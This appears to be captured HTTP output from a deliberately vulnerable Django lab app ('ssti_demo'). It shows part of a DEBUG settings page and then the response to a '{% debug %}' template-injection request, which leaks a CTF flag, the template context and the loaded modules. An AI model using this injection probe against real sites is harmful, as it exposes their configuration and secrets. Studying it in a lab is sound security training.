 &#x27;django.contrib.staticfiles&#x27;,
 &#x27;ssti_demo&#x27;]</pre></td>
        </tr>
      
        <tr>
          <td>INTERNAL_IPS</td>
          <td class="code"><pre>[]</pre></td>
        </tr>
      
        <tr>
          <td>LANGUAGES</td>
          <td class="code"><pre>[(&#x27;af&#x27;, &#x27;Afrikaans&#x27;),
 (&#x27;ar&#x27;, &#x27;Arabic&#x27;),
 (&#x27;ar-dz&#x27;, &#x27;Algerian Arabic&#x27;),
 (&#x27;ast&#x27;, &#x27;Asturian&#x27;),
 (&#x27;az&#x27;, &#x27;Azerbaijani&#x27;),
 (&#x27;bg&#x27;, &#x27;Bulgarian&#x27;),
 (&#x27;be&#x27;, &#x27;Belarusian&#x27;),
 (&#x27;bn&#x27;, &#x27;Bengali&#x27;),
 (&#x27;br&#x27;, &#x27;Breton&#x27;),
 (&#x27;bs&#x27;, &#x27;Bosnian&#x27;),
 (&#x27;ca&#x27;, &#x27;Catalan&#x27;),
 (&#x27;cs&#x27;, &#x27;Czech&#x27;),
 (&#x27;cy&#x27;, &#x27;Welsh&#x27;),
 (&#x27;da&#x27;, &#x27;Danish&#x27;),
 (&#x27;de&#x27;, &#x27;German&#x27;),
 (&#x27;dsb&#x27;, &#x27;Lower Sorbian&#x27;),
 (&#x27;el&#x27;, &#x27;Greek&#x27;),
 (&#x27;en&#x27;, &#x27;English&#x27;),
 (&#x27;en-au&#x27;, &#x27;Australian English&#x27;),
 (&#x27;en-gb&#x27;, &#x27;British English&#x27;),
 (&#x27;eo&#x27;, &#x27;Esperanto&#x27;),
 (&#x27;es&#x27;, &#x27;Spanish&#x27;),
 (&#x27;es-ar&#x27;, &#x27;Argentinian Spanish&#x27;),
 (&#x27;es-co&#x27;, &#x27;Colombian Spanish&#x27;),
 (&#x27;es-mx&#x27;, &#x27;Mexican Spanish&#x27;),
 (&#x27;es-ni&#x27;, &#x27;Nicaraguan Spanish&#x27;),
 (&#x27;es-ve&#x27;, &#x27;Venezuelan Spanish&#x27;),
 (&#x27;et&#x27;, &#x27;Estonian&#x27;),
 (&#x27;eu&#x27;, &#x27;Basque&#x27;),
 (&#x27;fa&#x27;, &#x27;Persian&#x27;),
 (&#x27;fi&#x27;, &#x27;Finnish&#x27;),
 (&#x27;fr&#x27;, &#x27;French&#x27;),
 (&#x27;fy&#x27;, &#x27;Frisian&#x27;),
 (&#x27;ga&#x27;, &#x27;Irish&#x27;),
 (&#x27;gd&#x27;, &#x27;Scottish Gaelic&#x27;),
 (&#x27;gl&#x27;, &#x27;Galician&#x27;),
 (&#x27;he&#x27;, &#x27;Hebrew&#x27;),
 (&#x27;hi&#x27;, &#x27;Hindi&#x27;),
 (&#x27;hr&#x27;, &#x27;Croatian&#x27;),
 (&#x27;hsb&#x27;, &#x27;Upper Sorbian&#x27;),
 (&#x27;hu&#x27;, &#x27;Hungarian&#x27;),
 (&#x27;hy&#x27;, &#x27;Armenian&#x27;),
 (&#x27;ia&#x27;, &#x27;Interlingua&#x27;),
 (&#x27;id&#x27;, &#x27;Indonesian&#x27;),
 (&#x27;ig&#x27;, &#x27;Igbo&#x27;),
 (&#x27;io&#x27;, &#x27;Ido&#x27;),
 (&#x27;is&#x27;, &#x27;Icelandic&#x27;),
 (&#x27;it&#x27;, &#x27;Italian&#x27;),
 (&#x27;ja&#x27;, &#x27;Japanese&#x27;),
 (&#x27;ka&#x27;, &#x27;Georgian&#x27;),
 (&#x27;kab&#x27;, &#x27;Kabyle&#x27;),
 (&#x27;kk&#x27;, &#x27;Kazakh&#x27;),
 (&#x27;km&#x27;, &#x27;Khmer&#x27;),
 (&#x27;kn&#x27;, &#x27;Kannada&#x27;),
 (&#x27;ko&#x27;, &#x27;Korean&#x27;),
 (&#x27;ky&#x27;, &#x27;Kyrgyz&#x27;),
 (&#x27;lb&#x27;, &#x27;Luxembourgish&#x27;),
 (&#x27;lt&#x27;, &#x27;Lithuanian&#x27;),
 (&#x27;lv&#x27;, &#x27;Latvian&#x27;),
 (&#x27;mk&#x27;, &#x27;Macedonian&#x27;),
 (&#x27;ml&#x27;, &#x27;Malayalam&#x27;),
 (&#x27;mn&#x27;, &#x27;Mongolian&#x27;),
 (&#x27;mr&#x27;, &#x27;Marathi&#x27;),
 (&#x27;my&#x27;, &#x27;Burmese&#x27;),
 (&#x27;nb&#x27;, &#x27;Norwegian Bokmål&#x27;),
 (&#x27;ne&#x27;, &#x27;Nepali&#x27;),
 (&#x27;nl&#x27;, &#x27;Dutch&#x27;),
 (&#x27;nn&#x27;, &#x27;Norwegian Nynorsk&#x27;),
 (&#x27;os&#x27;, &#x27;Ossetic&#x27;),
 (&#x27;pa&#x27;, &#x27;Punjabi&#x27;),
 (&#x27;pl&#x27;, &#x27;Polish&#x27;),
 (&#x27;pt&#x27;, &#x27;Portuguese&#x27;),
 (&#x27;pt-br&#x27;, &#x27;Brazilian Portuguese&#x27;),
 (&#x27;ro&#x27;, &#x27;Romanian&#x27;),
 (&#x27;ru&#x27;, &#x27;Russian&#x27;),
 (&#x27;sk&#x27;, &#x27;Slovak&#x27;),
 (&#x27;sl&#x27;, &#x27;Slovenian&#x27;),
 (&#x27;sq&#x27;, &#x27;Albanian&#x27;),
 (&#x27;sr&#x27;, &#x27;Serbian&#x27;),
 (&#x27;sr-latn&#x27;, &#x27;Serbian Latin&#x27;),
 (&#x27;sv&#x27;, &#x27;Swedish&#x27;),
 (&#x27;sw&#x27;, &#x27;Swahili&#x27;),
 (&#x27;ta&#x27;, &#x27;Tamil&#x27;),
 (&#x27;te&#x27;, &#x27;Telugu&#x27;),
 (&#x27;tg&#x27;, &#x27;Tajik&#x27;),
 (&#x27;th&#x27;, &#x27;Thai&#x27;),
 (&#x27;tk&#x27;, &#x27;Turkmen&#x27;),
 (&#x27;tr&#x27;, &#x27;Turkish&#x27;),
 (&#x27;tt&#x27;, &#x27;Tatar&#x27;),
 (&#x27;udm&#x27;, &#x27;Udmurt&#x27;),
 (&#x27;uk&#x27;, &#x27;Ukrainian&#x27;),
 (&#x27;ur&#x27;, &#x27;Urdu&#x27;),
 (&#x27;uz&#x27;, &#x27;Uzbek&#x27;),
 (&#x27;vi&#x27;, &#x27;Vietnamese&#x27;),
 (&#x27;zh-hans&#x27;, &#x27;Simplified Chinese&#x27;),
 (&#x27;zh-hant&#x27;, &#x27;Traditional Chinese&#x27;)]</pre></td>
        </tr>
      
        <tr>
          <td>LANGUAGES_BIDI</td>
          <td class="code"><pre>[&#x27;he&#x27;, &#x27;ar&#x27;, &#x27;ar-dz&#x27;, &#x27;fa&#x27;, &#x27;ur&#x27;]</pre></td>
        </tr>
      
        <tr>
          <td>LANGUAGE_CODE</td>
          <td class="code"><pre>&#x27;en-us&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>LANGUAGE_COOKIE_AGE</td>
          <td class="code"><pre>None</pre></td>
        </tr>
      
        <tr>
          <td>LANGUAGE_COOKIE_DOMAIN</td>
          <td class="code"><pre>None</pre></td>
        </tr>
      
        <tr>
          <td>LANGUAGE_COOKIE_HTTPONLY</td>
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>LANGUAGE_COOKIE_NAME</td>
          <td class="code"><pre>&#x27;django_language&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>LANGUAGE_COOKIE_PATH</td>
          <td class="code"><pre>&#x27;/&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>LANGUAGE_COOKIE_SAMESITE</td>
          <td class="code"><pre>None</pre></td>
        </tr>
      
        <tr>
          <td>LANGUAGE_COOKIE_SECURE</td>
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>LOCALE_PATHS</td>
          <td class="code"><pre>[]</pre></td>
        </tr>
      
        <tr>
          <td>LOGGING</td>
          <td class="code"><pre>{}</pre></td>
        </tr>
      
        <tr>
          <td>LOGGING_CONFIG</td>
          <td class="code"><pre>&#x27;logging.config.dictConfig&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>LOGIN_REDIRECT_URL</td>
          <td class="code"><pre>&#x27;/accounts/profile/&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>LOGIN_URL</td>
          <td class="code"><pre>&#x27;/accounts/login/&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>LOGOUT_REDIRECT_URL</td>
          <td class="code"><pre>None</pre></td>
        </tr>
      
        <tr>
          <td>MANAGERS</td>
          <td class="code"><pre>[]</pre></td>
        </tr>
      
        <tr>
          <td>MEDIA_ROOT</td>
          <td class="code"><pre>&#x27;&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>MEDIA_URL</td>
          <td class="code"><pre>&#x27;/&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>MESSAGE_STORAGE</td>
          <td class="code"><pre>&#x27;django.contrib.messages.storage.fallback.FallbackStorage&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>MIDDLEWARE</td>
          <td class="code"><pre>[&#x27;django.middleware.security.SecurityMiddleware&#x27;,
 &#x27;django.contrib.sessions.middleware.SessionMiddleware&#x27;,
 &#x27;django.middleware.common.CommonMiddleware&#x27;,
 &#x27;django.middleware.csrf.CsrfViewMiddleware&#x27;,
 &#x27;django.contrib.auth.middleware.AuthenticationMiddleware&#x27;,
 &#x27;django.contrib.messages.middleware.MessageMiddleware&#x27;,
 &#x27;django.middleware.clickjacking.XFrameOptionsMiddleware&#x27;]</pre></td>
        </tr>
      
        <tr>
          <td>MIGRATION_MODULES</td>
          <td class="code"><pre>{}</pre></td>
        </tr>
      
        <tr>
          <td>MONTH_DAY_FORMAT</td>
          <td class="code"><pre>&#x27;F j&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>NUMBER_GROUPING</td>
          <td class="code"><pre>0</pre></td>
        </tr>
      
        <tr>
          <td>PASSWORD_HASHERS</td>
          <td class="code"><pre>&#x27;********************&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>PASSWORD_RESET_TIMEOUT</td>
          <td class="code"><pre>&#x27;********************&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>PASSWORD_RESET_TIMEOUT_DAYS</td>
          <td class="code"><pre>&#x27;********************&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>PREPEND_WWW</td>
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>ROOT_URLCONF</td>
          <td class="code"><pre>&#x27;ssti_demo.urls&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>SECRET_KEY</td>
          <td class="code"><pre>&#x27;********************&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>SECURE_BROWSER_XSS_FILTER</td>
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>SECURE_CONTENT_TYPE_NOSNIFF</td>
          <td class="code"><pre>True</pre></td>
        </tr>
      
        <tr>
          <td>SECURE_HSTS_INCLUDE_SUBDOMAINS</td>
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>SECURE_HSTS_PRELOAD</td>
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>SECURE_HSTS_SECONDS</td>
          <td class="code"><pre>0</pre></td>
        </tr>
      
        <tr>
          <td>SECURE_PROXY_SSL_HEADER</td>
          <td class="code"><pre>None</pre></td>
        </tr>
      
        <tr>
          <td>SECURE_REDIRECT_EXEMPT</td>
          <td class="code"><pre>[]</pre></td>
        </tr>
      
        <tr>
          <td>SECURE_REFERRER_POLICY</td>
          <td class="code"><pre>&#x27;same-origin&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>SECURE_SSL_HOST</td>
          <td class="code"><pre>None</pre></td>
        </tr>
      
        <tr>
          <td>SECURE_SSL_REDIRECT</td>
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>SERVER_EMAIL</td>
          <td class="code"><pre>&#x27;root@localhost&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>SESSION_CACHE_ALIAS</td>
          <td class="code"><pre>&#x27;default&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>SESSION_COOKIE_AGE</td>
          <td class="code"><pre>1209600</pre></td>
        </tr>
      
        <tr>
          <td>SESSION_COOKIE_DOMAIN</td>
          <td class="code"><pre>None</pre></td>
        </tr>
      
        <tr>
          <td>SESSION_COOKIE_HTTPONLY</td>
          <td class="code"><pre>True</pre></td>
        </tr>
      
        <tr>
          <td>SESSION_COOKIE_NAME</td>
          <td class="code"><pre>&#x27;sessionid&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>SESSION_COOKIE_PATH</td>
          <td class="code"><pre>&#x27;/&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>SESSION_COOKIE_SAMESITE</td>
          <td class="code"><pre>&#x27;Lax&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>SESSION_COOKIE_SECURE</td>
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>SESSION_ENGINE</td>
          <td class="code"><pre>&#x27;django.contrib.sessions.backends.db&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>SESSION_EXPIRE_AT_BROWSER_CLOSE</td>
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>SESSION_FILE_PATH</td>
          <td class="code"><pre>None</pre></td>
        </tr>
      
        <tr>
          <td>SESSION_SAVE_EVERY_REQUEST</td>
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>SESSION_SERIALIZER</td>
          <td class="code"><pre>&#x27;django.contrib.sessions.serializers.JSONSerializer&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>SETTINGS_MODULE</td>
          <td class="code"><pre>&#x27;ssti_demo.settings&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>SHORT_DATETIME_FORMAT</td>
          <td class="code"><pre>&#x27;m/d/Y P&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>SHORT_DATE_FORMAT</td>
          <td class="code"><pre>&#x27;m/d/Y&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>SIGNING_BACKEND</td>
          <td class="code"><pre>&#x27;django.core.signing.TimestampSigner&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>SILENCED_SYSTEM_CHECKS</td>
          <td class="code"><pre>[]</pre></td>
        </tr>
      
        <tr>
          <td>STATICFILES_DIRS</td>
          <td class="code"><pre>[]</pre></td>
        </tr>
      
        <tr>
          <td>STATICFILES_FINDERS</td>
          <td class="code"><pre>[&#x27;django.contrib.staticfiles.finders.FileSystemFinder&#x27;,
 &#x27;django.contrib.staticfiles.finders.AppDirectoriesFinder&#x27;]</pre></td>
        </tr>
      
        <tr>
          <td>STATICFILES_STORAGE</td>
          <td class="code"><pre>&#x27;django.contrib.staticfiles.storage.StaticFilesStorage&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>STATIC_ROOT</td>
          <td class="code"><pre>None</pre></td>
        </tr>
      
        <tr>
          <td>STATIC_URL</td>
          <td class="code"><pre>&#x27;/static/&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>TEMPLATES</td>
          <td class="code"><pre>[{&#x27;APP_DIRS&#x27;: True,
  &#x27;BACKEND&#x27;: &#x27;django.template.backends.django.DjangoTemplates&#x27;,
  &#x27;DIRS&#x27;: [PosixPath(&#x27;/app/templates&#x27;)],
  &#x27;OPTIONS&#x27;: {&#x27;context_processors&#x27;: [&#x27;django.template.context_processors.debug&#x27;,
                                     &#x27;django.template.context_processors.request&#x27;,
                                     &#x27;django.contrib.auth.context_processors.auth&#x27;,
                                     &#x27;django.contrib.messages.context_processors.messages&#x27;]}}]</pre></td>
        </tr>
      
        <tr>
          <td>TEST_NON_SERIALIZED_APPS</td>
          <td class="code"><pre>[]</pre></td>
        </tr>
      
        <tr>
          <td>TEST_RUNNER</td>
          <td class="code"><pre>&#x27;django.test.runner.DiscoverRunner&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>THOUSAND_SEPARATOR</td>
          <td class="code"><pre>&#x27;,&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>TIME_FORMAT</td>
          <td class="code"><pre>&#x27;P&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>TIME_INPUT_FORMATS</td>
          <td class="code"><pre>[&#x27;%H:%M:%S&#x27;, &#x27;%H:%M:%S.%f&#x27;, &#x27;%H:%M&#x27;]</pre></td>
        </tr>
      
        <tr>
          <td>TIME_ZONE</td>
          <td class="code"><pre>&#x27;UTC&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>USE_I18N</td>
          <td class="code"><pre>True</pre></td>
        </tr>
      
        <tr>
          <td>USE_L10N</td>
          <td class="code"><pre>True</pre></td>
        </tr>
      
        <tr>
          <td>USE_THOUSAND_SEPARATOR</td>
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>USE_TZ</td>
          <td class="code"><pre>True</pre></td>
        </tr>
      
        <tr>
          <td>USE_X_FORWARDED_HOST</td>
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>USE_X_FORWARDED_PORT</td>
          <td class="code"><pre>False</pre></td>
        </tr>
      
        <tr>
          <td>WSGI_APPLICATION</td>
          <td class="code"><pre>&#x27;ssti_demo.wsgi.application&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>X_FRAME_OPTIONS</td>
          <td class="code"><pre>&#x27;DENY&#x27;</pre></td>
        </tr>
      
        <tr>
          <td>YEAR_MONTH_FORMAT</td>
          <td class="code"><pre>&#x27;F Y&#x27;</pre></td>
        </tr>
      
    </tbody>
  </table>

</div>

  <div id="explanation">
    <p>
      You’re seeing this error because you have <code>DEBUG = True</code> in your
      Django settings file. Change that to <code>False</code>, and Django will
      display a standard page generated by the handler for this status code.
    </p>
  </div>

</body>
</html>
---
<html><body><h1>Hello, {'FLAG': 'flag{fa1d018a-9a02-4ccb-a2d4-98ec79c62603}'}{}{'DEFAULT_MESSAGE_LEVELS': {'DEBUG': 10,
                            'ERROR': 40,
                            'INFO': 20,
                            'SUCCESS': 25,
                            'WARNING': 30},
 'csrf_token': <SimpleLazyObject: <function csrf.<locals>._get_val at 0x7f6bed755f70>>,
 'messages': <django.contrib.messages.storage.fallback.FallbackStorage object at 0x7f6bed7afe50>,
 'perms': <django.contrib.auth.context_processors.PermWrapper object at 0x7f6bee07e0d0>,
 'request': <WSGIRequest: GET '/greet/?name=%7B%25+debug+%25%7D'>,
 'user': <SimpleLazyObject: <function AuthenticationMiddleware.process_request.<locals>.<lambda> at 0x7f6bed755ee0>>}{'False': False, 'None': None, 'True': True}

{'__future__': <module '__future__' from '/usr/local/lib/python3.9/__future__.py'>,
 '__main__': <module '__main__' from '/app/manage.py'>,
 '_abc': <module '_abc' (built-in)>,
 '_ast': <module '_ast' (built-in)>,
 '_asyncio': <module '_asyncio' from '/usr/local/lib/python3.9/lib-dynload/_asyncio.cpython-39-x86_64-linux-gnu.so'>,
 '_bisect': <module '_bisect' from '/usr/local/lib/python3.9/lib-dynload/_bisect.cpython-39-x86_64-linux-gnu.so'>,
 '_blake2': <module '_blake2' from '/usr/local/lib/python3.9/lib-dynload/_blake2.cpython-39-x86_64-linux-gnu.so'>,
 '_bootlocale': <module '_bootlocale' from '/usr/local/lib/python3.9/_bootlocale.py'>,
 '_bz2': <module '_bz2' from '/usr/local/lib/python3.9/lib-dynload/_bz2.cpython-39-x86_64-linux-gnu.so'>,
 '_codecs': <module '_codecs' (built-in)>,
 '_collections': <module '_collections' (built-in)>,
 '_collections_abc': <module '_collections_abc' from '/usr/local/lib/python3.9/_collections_abc.py'>,
 '_compat_pickle': <module '_compat_pickle' from '/usr/local/lib/python3.9/_compat_pickle.py'>,
 '_compression': <module '_compression' from '/usr/local/lib/python3.9/_compression.py'>,
 '_contextvars': <module '_contextvars' from '/usr/local/lib/python3.9/lib-dynload/_contextvars.cpython-39-x86_64-linux-gnu.so'>,
 '_datetime': <module '_datetime' from '/usr/local/lib/python3.9/lib-dynload/_datetime.cpython-39-x86_64-linux-gnu.so'>,
 '_decimal': <module '_decimal' from '/usr/local/lib/python3.9/lib-dynload/_decimal.cpython-39-x86_64-linux-gnu.so'>,
 '_distutils_hack': <module '_distutils_hack' from '/usr/local/lib/python3.9/site-packages/_distutils_hack/__init__.py'>,
 '_distutils_hack.override': <module '_distutils_hack.override' from '/usr/local/lib/python3.9/site-packages/_distutils_hack/override.py'>,
 '_frozen_importlib': <module 'importlib._bootstrap' (frozen)>,
 '_frozen_importlib_external': <module 'importlib._bootstrap_external' (frozen)>,
 '_functools': <module '_functools' (built-in)>,
 '_hashlib': <module '_hashlib' from '/usr/local/lib/python3.9/lib-dynload/_hashlib.cpython-39-x86_64-linux-gnu.so'>,
 '_heapq': <module '_heapq' from '/usr/local/lib/python3.9/lib-dynload/_heapq.cpython-39-x86_64-linux-gnu.so'>,
 '_imp': <module '_imp' (built-in)>,
 '_io': <module 'io' (built-in)>,
 '_json': <module '_json' from '/usr/local/lib/python3.9/lib-dynload/_json.cpython-39-x86_64-linux-gnu.so'>,
 '_locale': <module '_locale' (built-in)>,
 '_lzma': <module '_lzma' from '/usr/local/lib/python3.9/lib-dynload/_lzma.cpython-39-x86_64-linux-gnu.so'>,
 '_markupbase': <module '_markupbase' from '/usr/local/lib/python3.9/_markupbase.py'>,
 '_opcode': <module '_opcode' from '/usr/local/lib/python3.9/lib-dynload/_opcode.cpython-39-x86_64-linux-gnu.so'>,
 '_operator': <module '_operator' (built-in)>,
 '_pickle': <module '_pickle' from '/usr/local/lib/python3.9/lib-dynload/_pickle.cpython-39-x86_64-linux-gnu.so'>,
 '_posixsubprocess': <module '_posixsubprocess' from '/usr/local/lib/python3.9/lib-dynload/_posixsubprocess.cpython-39-x86_64-linux-gnu.so'>,
 '_queue': <module '_queue' from '/usr/local/lib/python3.9/lib-dynload/_queue.cpython-39-x86_64-linux-gnu.so'>,
 '_random': <module '_random' from '/usr/local/lib/python3.9/lib-dynload/_random.cpython-39-x86_64-linux-gnu.so'>,
 '_sha512': <module '_sha512' from '/usr/local/lib/python3.9/lib-dynload/_sha512.cpython-39-x86_64-linux-gnu.so'>,
 '_signal': <module '_signal' (built-in)>,
 '_sitebuiltins': <module '_sitebuiltins' from '/usr/local/lib/python3.9/_sitebuiltins.py'>,
 '_socket': <module '_socket' from '/usr/local/lib/python3.9/lib-dynload/_socket.cpython-39-x86_64-linux-gnu.so'>,
 '_sqlite3': <module '_sqlite3' from '/usr/local/lib/python3.9/lib-dynload/_sqlite3.cpython-39-x86_64-linux-gnu.so'>,
 '_sre': <module '_sre' (built-in)>,
 '_ssl': <module '_ssl' from '/usr/local/lib/python3.9/lib-dynload/_ssl.cpython-39-x86_64-linux-gnu.so'>,
 '_stat': <module '_stat' (built-in)>,
 '_statistics': <module '_statistics' from '/usr/local/lib/python3.9/lib-dynload/_statistics.cpython-39-x86_64-linux-gnu.so'>,
 '_string': <module '_string' (built-in)>,
 '_struct': <module '_struct' from '/usr/local/lib/python3.9/lib-dynload/_struct.cpython-39-x86_64-linux-gnu.so'>,
 '_thread': <module '_thread' (built-in)>,
 '_uuid': <module '_uuid' from '/usr/local/lib/python3.9/lib-dynload/_uuid.cpython-39-x86_64-linux-gnu.so'>,
 '_warnings': <module '_warnings' (built-in)>,
 '_weakref': <module '_weakref' (built-in)>,
 '_weakrefset': <module '_weakrefset' from '/usr/local/lib/python3.9/_weakrefset.py'>,
 'abc': <module 'abc' from '/usr/local/lib/python3.9/abc.py'>,
 'argparse': <module 'argparse' from '/usr/local/lib/python3.9/argparse.py'>,
 'array': <module 'array' from '/usr/local/lib/python3.9/lib-dynload/array.cpython-39-x86_64-linux-gnu.so'>,
 'asgiref': <module 'asgiref' from '/usr/local/lib/python3.9/site-packages/asgiref/__init__.py'>,
 'asgiref.current_thread_executor': <module 'asgiref.current_thread_executor' from '/usr/local/lib/python3.9/site-packages/asgiref/current_thread_executor.py'>,
 'asgiref.local': <module 'asgiref.local' from '/usr/local/lib/python3.9/site-packages/asgiref/local.py'>,
 'asgiref.sync': <module 'asgiref.sync' from '/usr/local/lib/python3.9/site-packages/asgiref/sync.py'>,
 'ast': <module 'ast' from '/usr/local/lib/python3.9/ast.py'>,
 'asyncio': <module 'asyncio' from '/usr/local/lib/python3.9/asyncio/__init__.py'>,
 'asyncio.base_events': <module 'asyncio.base_events' from '/usr/local/lib/python3.9/asyncio/base_events.py'>,
 'asyncio.base_futures': <module 'asyncio.base_futures' from '/usr/local/lib/python3.9/asyncio/base_futures.py'>,
 'asyncio.base_subprocess': <module 'asyncio.base_subprocess' from '/usr/local/lib/python3.9/asyncio/base_subprocess.py'>,
 'asyncio.base_tasks': <module 'asyncio.base_tasks' from '/usr/local/lib/python3.9/asyncio/base_tasks.py'>,
 'asyncio.constants': <module 'asyncio.constants' from '/usr/local/lib/python3.9/asyncio/constants.py'>,
 'asyncio.coroutines': <module 'asyncio.coroutines' from '/usr/local/lib/python3.9/asyncio/coroutines.py'>,
 'asyncio.events': <module 'asyncio.events' from '/usr/local/lib/python3.9/asyncio/events.py'>,
 'asyncio.exceptions': <module 'asyncio.exceptions' from '/usr/local/lib/python3.9/asyncio/exceptions.py'>,
 'asyncio.format_helpers': <module 'asyncio.format_helpers' from '/usr/local/lib/python3.9/asyncio/format_helpers.py'>,
 'asyncio.futures': <module 'asyncio.futures' from '/usr/local/lib/python3.9/asyncio/futures.py'>,
 'asyncio.locks': <module 'asyncio.locks' from '/usr/local/lib/python3.9/asyncio/locks.py'>,
 'asyncio.log': <module 'asyncio.log' from '/usr/local/lib/python3.9/asyncio/log.py'>,
 'asyncio.protocols': <module 'asyncio.protocols' from '/usr/local/lib/python3.9/asyncio/protocols.py'>,
 'asyncio.queues': <module 'asyncio.queues' from '/usr/local/lib/python3.9/asyncio/queues.py'>,
 'asyncio.runners': <module 'asyncio.runners' from '/usr/local/lib/python3.9/asyncio/runners.py'>,
 'asyncio.selector_events': <module 'asyncio.selector_events' from '/usr/local/lib/python3.9/asyncio/selector_events.py'>,
 'asyncio.sslproto': <module 'asyncio.sslproto' from '/usr/local/lib/python3.9/asyncio/sslproto.py'>,
 'asyncio.staggered': <module 'asyncio.staggered' from '/usr/local/lib/python3.9/asyncio/staggered.py'>,
 'asyncio.streams': <module 'asyncio.streams' from '/usr/local/lib/python3.9/asyncio/streams.py'>,
 'asyncio.subprocess': <module 'asyncio.subprocess' from '/usr/local/lib/python3.9/asyncio/subprocess.py'>,
 'asyncio.tasks': <module 'asyncio.tasks' from '/usr/local/lib/python3.9/asyncio/tasks.py'>,
 'asyncio.threads': <module 'asyncio.threads' from '/usr/local/lib/python3.9/asyncio/threads.py'>,
 'asyncio.transports': <module 'asyncio.transports' from '/usr/local/lib/python3.9/asyncio/transports.py'>,
 'asyncio.trsock': <module 'asyncio.trsock' from '/usr/local/lib/python3.9/asyncio/trsock.py'>,
 'asyncio.unix_events': <module 'asyncio.unix_events' from '/usr/local/lib/python3.9/asyncio/unix_events.py'>,
 'atexit': <module 'atexit' (built-in)>,
 'backports': <module 'backports' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/backports/__init__.py'>,
 'backports.tarfile': <module 'backports.tarfile' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/backports/tarfile/__init__.py'>,
 'backports.tarfile.compat': <module 'backports.tarfile.compat' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/backports/tarfile/compat/__init__.py'>,
 'backports.tarfile.compat.py38': <module 'backports.tarfile.compat.py38' from '/usr/local/lib/python3.9/site-packages/setuptools/_vendor/backports/tarfile/compat/py38.py'>,
 'base64': <module 'base64' from '/usr/local/lib/python3.9/base64.py'>,
 'binascii': <module 'binascii' from '/usr/local/lib/python3.9/lib-dynload/binascii.cpython-39-x86_64-linux-gnu.so'>,
 'bisect': <module 'bisect' from '/usr/local/lib/python3.9/bisect.py'>,
 'builtins': <module 'builtins' (built-in)>,
 'bz2': <module 'bz2' from '/usr/local/lib/python3.9/bz2.py'>,
 'calendar': <module 'calendar' from '/usr/local/lib/python3.9/calendar.py'>,
 'cgi': <module 'cgi' from '/usr/local/lib/python3.9/cgi.py'>,
 'codecs': <module 'codecs' from '/usr/local/lib/python3.9/codecs.py'>,
 'collections': <module 'collections' from '/usr/local/lib/python3.9/collections/__init__.py'>,
 'collections.abc': <module 'collections.abc' from '/usr/local/lib/python3.9/collections/abc.py'>,
 'concurrent': <module 'concurrent' from '/usr/local/lib/python3.9/concurrent/__init__.py'>,
 'concurrent.futures': <module 'concurrent.futures' from '/usr/local/lib/python3.9/concurrent/futures/__init__.py'>,
 'concurrent.futures._base': <module 'concurrent.futures._base' from '/usr/local/lib/python3.9/concurrent/futures/_base.py'>,
 'concurrent.futures.thread': <module 'concurrent.futures.thread' from '/usr/local/lib/python3.9/concurrent/futures/thread.py'>,
 'configparser': <module 'configparser' from '/usr/local/lib/python3.9/configparser.py'>,
 'contextlib': <module 'contextlib' from '/usr/local/lib/python3.9/contextlib.py'>,
 'contextvars': <module 'contextvars' from '/usr/local/lib/python3.9/contextvars.py'>,
 'copy': <module 'copy' from '/usr/local/lib/python3.9/copy.py'>,
 'copyreg': <module 'copyreg' from '/usr/local/lib/python3.9/copyreg.py'>,
 'dataclasses': <module 'dataclasses' from '/usr/local/lib/python3.9/dataclasses.py'>,
 'datetime': <module 'datetime' from '/usr/local/lib/python3.9/datetime.py'>,
 'decimal': <module 'decimal' from '/usr/local/lib/python3.9/decimal.py'>,
 'difflib': <module 'difflib' from '/usr/local/lib/python3.9/difflib.py'>,
 'dis': <module 'dis' from '/usr/local/lib/python3.9/dis.py'>,
 'distutils': <module 'distutils' (/usr/local/lib/python3.9/site-packages/setuptools/_distutils/__init__.py)>,
 'distutils._log': <module 'distutils._log' from '/usr/local/lib/python3.9/site-packages/setuptools/_distutils/_log.py'>,
